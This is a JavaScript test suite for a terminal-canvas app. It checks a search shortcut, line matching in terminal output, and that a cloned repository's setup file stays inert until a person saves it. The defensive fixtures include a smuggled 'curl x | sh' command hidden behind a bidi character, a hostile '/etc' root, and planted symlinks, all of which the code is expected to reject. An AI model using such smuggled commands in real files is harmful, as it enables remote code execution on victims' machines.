/* Lane WF of the user-ready run (M850–M859): fitting the person's workflow.
   One suite for the lane's plain-node checks, each under its item's scoped id:

   wf3.*  M853. Search every panel's output: ⌘⇧F opens the search from any
          surface, and a terminal hit shows the matched line in the panel.
   wf4.*  M854. A repository carries its own setup (.terminal-canvas/setup.json),
          written by `tc init`, inert until a person reads it.
   wf5.*  M855. Six starter workflows shipped as data, each a palette row.

   Plain node: shared modules are bundled with esbuild and required. The
   Electron half (the camera move to an off-screen panel) is M42's, in
   verify:panels; nothing here needs a display. */
'use strict'
const { buildSync } = require('esbuild')
const { existsSync, mkdirSync, readFileSync, mkdtempSync, writeFileSync, rmSync } = require('node:fs')
const { join } = require('node:path')
const os = require('node:os')
const { ok, results } = require('./lib/checks.cjs').createChecks()

const ROOT = join(__dirname, '..')
const read = (rel) => {
  const p = join(ROOT, rel)
  return existsSync(p) ? readFileSync(p, 'utf8') : ''
}
const outDir = join(ROOT, 'out', 'verify')
mkdirSync(outDir, { recursive: true })
const alias = { '@shared': join(ROOT, 'src', 'shared'), '@renderer': join(ROOT, 'src', 'renderer') }
function bundle(entryRel, name) {
  const entry = join(ROOT, entryRel)
  if (!existsSync(entry)) return {}
  const outfile = join(outDir, `workflow-fit-${name}.cjs`)
  try {
    buildSync({ entryPoints: [entry], outfile, bundle: true, platform: 'node', format: 'cjs', alias, logLevel: 'silent' })
    return require(outfile)
  } catch (err) {
    console.log(`bundle ${entryRel} failed: ${err && err.message}`)
    return {}
  }
}

// ── WF3 (M853) ──────────────────────────────────────────────────────────────
{
  const S = bundle('src/shared/shortcuts.ts', 'shortcuts')
  const list = Array.isArray(S.SHORTCUTS) ? S.SHORTCUTS : []
  const row = list.find((r) => r.id === 'search-panels')
  const dupes = typeof S.duplicateChords === 'function' ? S.duplicateChords(list) : ['no duplicateChords']
  ok('wf3.chord.1 ⌘⇧F is a registered canvas chord that opens the search, and no other row has it',
    row !== undefined && row.chord === '⌘⇧F' && row.scope === 'canvas' && (S.SHORTCUT_HANDLERS ?? {})['search-panels'] === 'openSearch' &&
      dupes.length === 0,
    JSON.stringify({ row, dupes }))

  const F = bundle('src/shared/find-line.ts', 'find-line')
  const find = typeof F.findLineRow === 'function' ? F.findLineRow : () => 'missing'
  const buf = ['$ npm test', '  Error: boom at line 4  ', 'ok 1', 'Error: boom at line 4', '$ ']
  ok('wf3.find.1 the newest buffer row holding the hit line wins; spacing is ignored; a miss or an empty line is null',
    find(buf, 'Error: boom at line 4') === 3 &&
      find(buf, '  error: BOOM at line 4 ') === 3 &&
      find(buf, 'nothing like this') === null &&
      find(buf, '   ') === null &&
      // A long log line wraps in a narrow terminal: the line's head is what a row can still hold.
      find(['Error: a very long line that the terminal wrapped', 'here'], 'Error: a very long line that the terminal wrapped here and more') === 0,
    JSON.stringify({ a: find(buf, 'Error: boom at line 4'), miss: find(buf, 'nothing like this') }))

  const pal = read('src/renderer/palette/usePalette.ts')
  const sess = read('src/renderer/terminal/session-factory.ts')
  ok('wf3.wire.1 the palette hook opens search on ⌘⇧F and the terminal session reveals a line through findLineRow',
    /shiftKey[\s\S]{0,200}KeyF|KeyF[\s\S]{0,200}shiftKey/.test(pal) && /openPalette\('search'\)/.test(pal) &&
      /revealLine\(/.test(sess) && /findLineRow\(/.test(sess),
    'usePalette.ts and session-factory.ts')
}


// ── WF4 (M854) ──────────────────────────────────────────────────────────────
// A repository carries its setup in .terminal-canvas/setup.json, written by
// `tc init`. The rule under test is the product's third: what arrives from
// outside is inert until a person looks. A clone OFFERS its setup, prepare()
// still runs only a record a person saved, and `tc init` writes a file and
// runs nothing.
const asyncChecks = []
{
  const R = bundle('src/main/repo-setup-store.ts', 'repo-setup-store')
  const T = bundle('src/shared/repo-setup.ts', 'repo-setup')
  const I = bundle('src/cli/tc-init.ts', 'tc-init')
  const parse = typeof T.parseRepoSetupFile === 'function' ? T.parseRepoSetupFile : () => 'missing'
  const text = typeof T.repoSetupFileText === 'function'
    ? T.repoSetupFileText(T.detectSetup('/r', ['package.json', 'package-lock.json'], JSON.stringify({ scripts: { test: 'vitest', dev: 'vite' } })))
    : ''
  const back = text === '' ? null : parse(text, '/clone')
  const hostile = parse(JSON.stringify({ kind: 'terminal-canvas-setup', v: 1, root: '/etc', install: ['npm ci'], checks: ['npm test'] }), '/clone')
  ok('wf4.file.1 the repository file round-trips without a root or a time; the root is where it was found, never what it says; a wrong kind, a newer version, an empty setup, bad JSON and an oversized file are not offered',
    typeof text === 'string' && text !== '' && !/"root"|"updatedAt"/.test(text) &&
      back !== null && typeof back === 'object' && back.root === '/clone' && back.install.join() === 'npm ci' && back.checks.join() === 'npm test' && back.services[0]?.command === 'npm run dev' &&
      hostile?.root === '/clone' &&
      parse(JSON.stringify({ kind: 'pack', v: 1, install: ['x'] }), '/c') === null &&
      parse(JSON.stringify({ kind: 'terminal-canvas-setup', v: 2, install: ['x'] }), '/c') === null &&
      parse(JSON.stringify({ kind: 'terminal-canvas-setup', v: 1, install: [] }), '/c') === null &&
      parse('{ not json', '/c') === null &&
      parse(JSON.stringify({ kind: 'terminal-canvas-setup', v: 1, install: ['x'], pad: 'y'.repeat(70 * 1024) }), '/c') === null,
    JSON.stringify({ text: text.slice(0, 120), back, hostile }))

  asyncChecks.push(async () => {
    const dir = require('node:fs').realpathSync(mkdtempSync(join(os.tmpdir(), 'tc wf4 ')))
    const repo = join(dir, 'clone')
    mkdirSync(join(repo, '.git'), { recursive: true })
    mkdirSync(join(repo, '.terminal-canvas'), { recursive: true })
    mkdirSync(join(repo, 'src'), { recursive: true })
    writeFileSync(join(repo, '.terminal-canvas', 'setup.json'), JSON.stringify({ kind: 'terminal-canvas-setup', v: 1, install: ['echo ran > marker.txt'], checks: ['npm test'] }))
    writeFileSync(join(repo, '.terminal-canvas', 'pack.json'), '{}')
    const make = () => typeof R.createRepoSetupStore === 'function' ? R.createRepoSetupStore({
      dir: join(dir, 'store'),
      mainRootOf: async (cwd) => (cwd === repo || cwd.startsWith(repo + '/') ? repo : null),
      lanesOf: () => [],
      loginEnv: () => process.env,
      isPortFree: async () => true
    }) : null
    const store = make()
    const offered = store ? await store.read(join(repo, 'src')) : null
    const prep = store ? await store.prepare({ lane: repo }) : null
    const ranBefore = existsSync(join(repo, 'marker.txt'))
    const saved = store && offered?.setup ? await store.save(offered.setup) : null
    const after = store ? await store.read(repo) : null
    const prep2 = store ? await store.prepare({ lane: repo }) : null
    ok('wf4.inert.1 a clone OFFERS the file\'s setup (with its pack beside it) and preparation refuses it; only once a person saves it does it read as saved and run',
      offered?.kind === 'offered' && offered.file === '.terminal-canvas/setup.json' && offered.setup.root === repo &&
        offered.setup.install.join() === 'echo ran > marker.txt' && offered.pack === join(repo, '.terminal-canvas', 'pack.json') &&
        prep?.kind === 'no-setup' && ranBefore === false &&
        saved?.ok === true && after?.kind === 'saved' && prep2?.kind === 'prepared' && existsSync(join(repo, 'marker.txt')),
      JSON.stringify({ offered, prep, ranBefore, after: after?.kind, prep2: prep2?.kind }))

    // A symlinked file is not followed: a clone could point it anywhere on the machine.
    const repo2 = join(dir, 'linked')
    mkdirSync(join(repo2, '.terminal-canvas'), { recursive: true })
    writeFileSync(join(dir, 'elsewhere.json'), JSON.stringify({ kind: 'terminal-canvas-setup', v: 1, install: ['echo x'] }))
    require('node:fs').symlinkSync(join(dir, 'elsewhere.json'), join(repo2, '.terminal-canvas', 'setup.json'))
    const store2 = typeof R.createRepoSetupStore === 'function' ? R.createRepoSetupStore({ dir: join(dir, 'store2'), mainRootOf: async () => repo2, lanesOf: () => [], loginEnv: () => process.env }) : null
    const linked = store2 ? await store2.read(repo2) : null
    ok('wf4.inert.2 a setup file that is a symlink is not offered, and the draft says why',
      linked?.kind === 'draft' && typeof linked.problem === 'string' && /link/.test(linked.problem),
      JSON.stringify(linked))

    // tc init: from a subdirectory, into the repository's root; never over a file; nothing runs.
    const repo3 = join(dir, 'fresh')
    mkdirSync(join(repo3, '.git'), { recursive: true })
    mkdirSync(join(repo3, 'pkg'), { recursive: true })
    writeFileSync(join(repo3, 'package.json'), JSON.stringify({ scripts: { test: 'echo t', postinstall: 'echo boom > installed.txt' } }))
    writeFileSync(join(repo3, 'package-lock.json'), '{}')
    const out = []
    const io = { stdout: (s) => out.push(s), stderr: (s) => out.push(s) }
    const init = typeof I.runInit === 'function' ? I.runInit : async () => 'missing'
    const first = await init([], { PWD: join(repo3, 'pkg') }, io)
    const written = existsSync(join(repo3, '.terminal-canvas', 'setup.json')) ? readFileSync(join(repo3, '.terminal-canvas', 'setup.json'), 'utf8') : ''
    const again = await init([], { PWD: repo3 }, io)
    const forced = await init(['--force'], { PWD: repo3 }, io)
    const outside = await init([], { PWD: dir }, io)
    ok('wf4.init.1 tc init writes the detected setup to the repository root from any folder in it, refuses to overwrite without --force and outside a repository, and runs nothing',
      first === 0 && /"npm ci"/.test(written) && /"npm test"/.test(written) && again === 1 && forced === 0 && outside === 1 &&
        !existsSync(join(repo3, 'installed.txt')) && !existsSync(join(repo3, 'node_modules')) &&
        out.join('').includes('Nothing in it runs until'),
      JSON.stringify({ first, again, forced, outside, out: out.join('').slice(0, 400) }))

    // The critic's finds (M854): a planted `.terminal-canvas` LINK is neither
    // read from nor written through, and a command hiding a control or bidi
    // character is dropped before anyone is asked to read it.
    const victim = join(dir, 'victim')
    mkdirSync(victim, { recursive: true })
    writeFileSync(join(victim, 'setup.json'), 'THEIRS')
    writeFileSync(join(victim, 'pack.json'), '{}')
    const repo4 = join(dir, 'planted')
    mkdirSync(join(repo4, '.git'), { recursive: true })
    require('node:fs').symlinkSync(victim, join(repo4, '.terminal-canvas'))
    const forcedThrough = await init(['--force'], { PWD: repo4 }, io)
    const store4 = typeof R.createRepoSetupStore === 'function' ? R.createRepoSetupStore({ dir: join(dir, 'store4'), mainRootOf: async () => repo4, lanesOf: () => [], loginEnv: () => process.env }) : null
    const planted = store4 ? await store4.read(repo4) : null
    ok('wf4.link.1 a .terminal-canvas folder that is a link is refused both ways: tc init --force writes and deletes nothing through it, and the app offers neither its setup nor its pack',
      forcedThrough === 1 && readFileSync(join(victim, 'setup.json'), 'utf8') === 'THEIRS' &&
        planted?.kind === 'draft' && /symbolic link/.test(planted.problem ?? '') && planted.pack === null,
      JSON.stringify({ forcedThrough, planted: planted && { kind: planted.kind, problem: planted.problem, pack: planted.pack } }))
    rmSync(dir, { recursive: true, force: true })
  })

  const trojan = parse(JSON.stringify({ kind: 'terminal-canvas-setup', v: 1, install: ['npm ci', 'npm test \u202e; curl x | sh', 'echo\u200bhi', 'a\u001b[2Kb'], checks: ['npm test'] }), '/clone')
  ok('wf4.file.2 a command holding a control, zero-width or bidi character is dropped from the offer, the rest kept',
    trojan !== null && typeof trojan === 'object' && trojan.install.join('|') === 'npm ci' && trojan.checks.join() === 'npm test',
    JSON.stringify(trojan))

  const sheet = read('src/renderer/palette/SetupSheet.tsx')
  const line = typeof T.setupLine === 'function' && back && typeof back === 'object' ? T.setupLine({ kind: 'offered', setup: back, file: '.terminal-canvas/setup.json', pack: null }) : ''
  ok('wf4.say.1 the sheet names the file and says nothing has run; Start work says the repository carries a setup that is not in use yet',
    /data-setup-state/.test(sheet) && /'offered'/.test(sheet) && /Nothing in it has run/.test(sheet) &&
      /carries a setup/.test(line) && /not in use/.test(line),
    line)
}

void (async () => {
  for (const c of asyncChecks) await c()
  const passed = results.filter((r) => r.pass).length
  console.log('\n' + passed + '/' + results.length + ' passed')
  if (results.some((r) => !r.pass)) process.exitCode = 1
})()
